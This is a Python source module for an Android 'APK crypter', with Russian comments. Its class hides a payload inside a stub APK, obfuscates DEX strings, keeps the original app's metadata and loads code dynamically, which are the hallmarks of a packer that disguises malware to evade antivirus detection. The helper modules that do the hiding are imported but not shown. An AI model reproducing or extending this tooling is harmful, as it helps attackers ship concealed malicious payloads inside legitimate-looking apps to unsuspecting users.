"""Основной модуль криптера с обфускацией."""
import logging
import shutil
from pathlib import Path

from crypter_v2.core.payload_hider import PayloadHider
from crypter_v2.obfuscation.string_obfuscator import StringObfuscator
from crypter_v2.builder.stub_builder import StubBuilder

logger = logging.getLogger(__name__)


class APKCrypter:
    """
    APK Crypter v2 - Обфускация без шифрования.
    
    Особенности:
    - Скрытие payload без AES шифрования
    - Обфускация строк в DEX
    - Сохранение всех метаданных оригинального APK
    - Динамическая подгрузка
    """
    
    def __init__(self):
        self.temp_dir = Path("temp")
        self.output_dir = Path("output")
        self.temp_dir.mkdir(exist_ok=True)
        self.output_dir.mkdir(exist_ok=True)
        
        self.payload_hider = PayloadHider()
        self.string_obfuscator = StringObfuscator()
        self.stub_builder = StubBuilder()
        
        logger.info("APKCrypter v2 initialized (obfuscation mode)")
    
    def create_crypted_apk(self, apk_path: str) -> str:
        """
        Создает обфусцированный APK с скрытым payload.
        
        Args:
            apk_path: Путь к оригинальному APK
            
        Returns:
            Путь к созданному APK
        """
        original_name = Path(apk_path).stem
        logger.info(f"Creating obfuscated APK for: {original_name}")
        
        # Скрываем payload без шифрования
        hidden_payload = self.payload_hider.hide_payload(apk_path)
        logger.info(f"Payload hidden, size: {len(hidden_payload)} bytes")
        
        # Строим stub APK с обфускацией
        logger.info("Building stub APK with string obfuscation...")
        stub_apk = self.stub_builder.build_stub_apk(
            apk_path=apk_path,
            hidden_payload=hidden_payload,
            string_obfuscator=self.string_obfuscator,
            payload_hider=self.payload_hider
        )
        logger.info(f"Stub APK built: {stub_apk}")
        
        # Копируем в output
        output_apk = self.output_dir / f"{original_name}_obfuscated.apk"
        shutil.copy(stub_apk, output_apk)
        logger.info(f"Obfuscated APK ready: {output_apk}")
        
        return str(output_apk)
    
    def get_stats(self) -> dict:
        """Получить статистику обфускации."""
        return {
            "obfuscation_key": self.string_obfuscator.get_key_hex(),
            "payload_seed": self.payload_hider.get_seed_hex(),
            "mode": "obfuscation_only"
        }
